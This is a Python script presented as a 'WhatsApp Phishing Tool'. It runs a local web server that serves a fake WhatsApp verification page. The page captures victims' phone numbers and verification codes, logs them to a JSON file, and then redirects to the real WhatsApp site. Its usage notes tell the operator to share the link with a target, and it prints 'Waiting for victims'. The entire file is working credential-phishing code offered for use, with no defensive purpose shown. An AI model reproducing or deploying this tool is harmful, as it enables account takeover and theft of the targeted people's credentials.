"""
WhatsApp Phishing Tool
Developed by: Mr. Sabaz Ali Khan
Description: A simple phishing tool that captures WhatsApp credentials via a fake login page.
Usage: Run this script, share the generated URL with the target, and capture credentials.
"""

import http.server
import socketserver
import threading
import json
import os
from datetime import datetime

# Configuration
PORT = 8080
PHISHING_URL = f"http://localhost:{PORT}"
LOG_FILE = "captured_credentials.json"

# HTML Content for the Fake WhatsApp Login Page
HTML_CONTENT = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>WhatsApp Login</title>
    <style>
        body {
            font-family: 'Helvetica Neue', Helvetica, Arial, sans-serif;
            background-color: #f0f2f5;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            margin: 0;
        }
        .container {
            background: white;
            padding: 40px;
            border-radius: 10px;
            box-shadow: 0 4px 10px rgba(0,0,0,0.1);
            text-align: center;
            width: 300px;
        }
        .logo {
            width: 60px;
            margin-bottom: 20px;
        }
        h2 {
            color: #075e54;
            margin-bottom: 20px;
        }
        input[type="text"], input[type="password"] {
            width: 100%;
            padding: 12px;
            margin: 10px 0;
            border: 1px solid #ddd;
            border-radius: 5px;
            box-sizing: border-box;
        }
        button {
            background-color: #25d366;
            color: white;
            padding: 12px;
            border: none;
            border-radius: 5px;
            width: 100%;
            cursor: pointer;
            font-size: 16px;
        }
        button:hover {
            background-color: #128c7e;
        }
        .footer {
            margin-top: 20px;
            font-size: 12px;
            color: #888;
        }
    </style>
</head>
<body>
    <div class="container">
        <img src="https://upload.wikimedia.org/wikipedia/commons/6/6b/WhatsApp.svg" alt="WhatsApp Logo" class="logo">
        <h2>Verify Your Account</h2>
        <form id="loginForm" action="/submit" method="POST">
            <input type="text" name="phone" placeholder="Phone Number" required>
            <input type="password" name="code" placeholder="Verification Code" required>
            <button type="submit">Verify</button>
        </form>
        <div class="footer">
            <p>Securely verify your WhatsApp account.</p>
        </div>
    </div>
    <script>
        document.getElementById('loginForm').addEventListener('submit', function(e) {
            e.preventDefault();
            var phone = document.querySelector('input[name="phone"]').value;
            var code = document.querySelector('input[name="code"]').value;
            fetch('/submit', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json'
                },
                body: JSON.stringify({phone: phone, code: code})
            }).then(response => {
                window.location.href = 'https://web.whatsapp.com';
            });
        });
    </script>
</body>
</html>
"""

def log_credentials(phone, code):
    """Log captured credentials to a JSON file."""
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    credential = {
        "timestamp": timestamp,
        "phone": phone,
        "code": code
    }
    
    # Read existing data if file exists
    if os.path.exists(LOG_FILE):
        with open(LOG_FILE, 'r') as f:
            try:
                data = json.load(f)
            except json.JSONDecodeError:
                data = []
    else:
        data = []
    
    # Append new credential
    data.append(credential)
    
    # Write back to file
    with open(LOG_FILE, 'w') as f:
        json.dump(data, f, indent=4)
    
    print(f"[+] Credential Captured: Phone: {phone}, Code: {code}")

class PhishingHandler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == '/':
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(HTML_CONTENT.encode())
        else:
            self.send_response(404)
            self.end_headers()

    def do_POST(self):
        if self.path == '/submit':
            content_length = int(self.headers['Content-Length'])
            post_data = self.rfile.read(content_length)
            data = json.loads(post_data.decode('utf-8'))
            
            phone = data.get('phone', 'Unknown')
            code = data.get('code', 'Unknown')
            
            log_credentials(phone, code)
            
            self.send_response(200)
            self.send_header('Content-type', 'application/json')
            self.end_headers()
            self.wfile.write(b'{"status": "success"}')
        else:
            self.send_response(404)
            self.end_headers()

def run_server():
    with socketserver.TCPServer(("", PORT), PhishingHandler) as httpd:
        print(f"[*] Phishing Server started on http://{PHISHING_URL}")
        print("[*] Waiting for victims...")
        print("[*] Press Ctrl+C to stop.")
        try:
            httpd.serve_forever()
        except KeyboardInterrupt:
            print("\n[-] Server stopped.")

if __name__ == "__main__":
    # Banner by Mr. Sabaz Ali Khan
    banner = """
⬜⬜⬜⬜⬜⬜⬜⬜⬜⬛⬛⬛⬛⬜⬜⬜⬜⬜⬜⬜⬜
⬜⬜⬜⬜⬜⬜⬜⬛⬛⬛⬛⬛⬛⬛⬛⬜⬜⬜⬜⬜⬜
⬜⬜⬜⬜⬜⬜⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬜⬜⬜⬜⬜
⬜⬜⬜⬜⬜⬛⬛⬛⬛⬛⬛⬜⬜⬛⬛⬛⬜⬜⬜⬜⬜
⬜⬜⬜⬜⬜⬛⬛⬜⬛⬛⬜⬜⬜⬜⬛⬛⬛⬜⬜⬜⬜
⬜⬜⬛⬛⬜⬛⬜⬜⬜⬛⬜⬜⬜⬜⬛⬛⬛⬜⬛⬛⬜
⬜⬛⬛⬛⬜⬛⬜⬜⬜⬛⬜⬜⬜⬜⬛⬛⬛⬜⬛⬛⬛
⬜⬛⬛⬛⬜⬛⬛⬜⬛⬛⬛⬜⬜⬛⬛⬛⬛⬜⬛⬛⬛
⬜⬜⬜⬛⬛⬜⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬜⬛⬛⬜⬜
⬜⬜⬜⬜⬛⬛⬜⬛⬛⬜⬛⬛⬛⬛⬛⬜⬛⬛⬜⬜⬜
⬜⬜⬜⬜⬜⬛⬜⬛⬛⬜⬜⬛⬛⬛⬜⬜⬛⬜⬜⬜⬜
⬜⬜⬜⬜⬜⬜⬜⬛⬛⬛⬛⬛⬛⬛⬜⬜⬜⬜⬜⬜⬜
⬜⬜⬜⬜⬜⬜⬜⬛⬜⬛⬜⬛⬜⬛⬜⬛⬜⬜⬜⬜⬜
⬜⬜⬜⬜⬜⬛⬜⬛⬜⬛⬜⬛⬜⬜⬛⬛⬛⬜⬛⬛⬜
⬛⬛⬛⬜⬛⬛⬜⬛⬜⬛⬜⬛⬜⬜⬜⬜⬛⬛⬛⬛⬜
⬛⬛⬛⬛⬛⬜⬜⬜⬜⬜⬜⬜⬜⬜⬜⬜⬜⬛⬛⬛⬜
⬜⬛⬛⬛⬜⬜⬜⬜⬜⬜⬜⬜⬜⬜⬜⬜⬜⬛⬛⬜⬜
⬜⬜⬛⬛⬜⬜⬜⬜⬜⬜⬜⬜⬜⬜⬜⬜⬜⬜⬜⬜⬜
"""
    print(banner)
    print("[*] WhatsApp Phishing Tool by Mr. Sabaz Ali Khan")
    print("[*] Starting server...")
    run_server()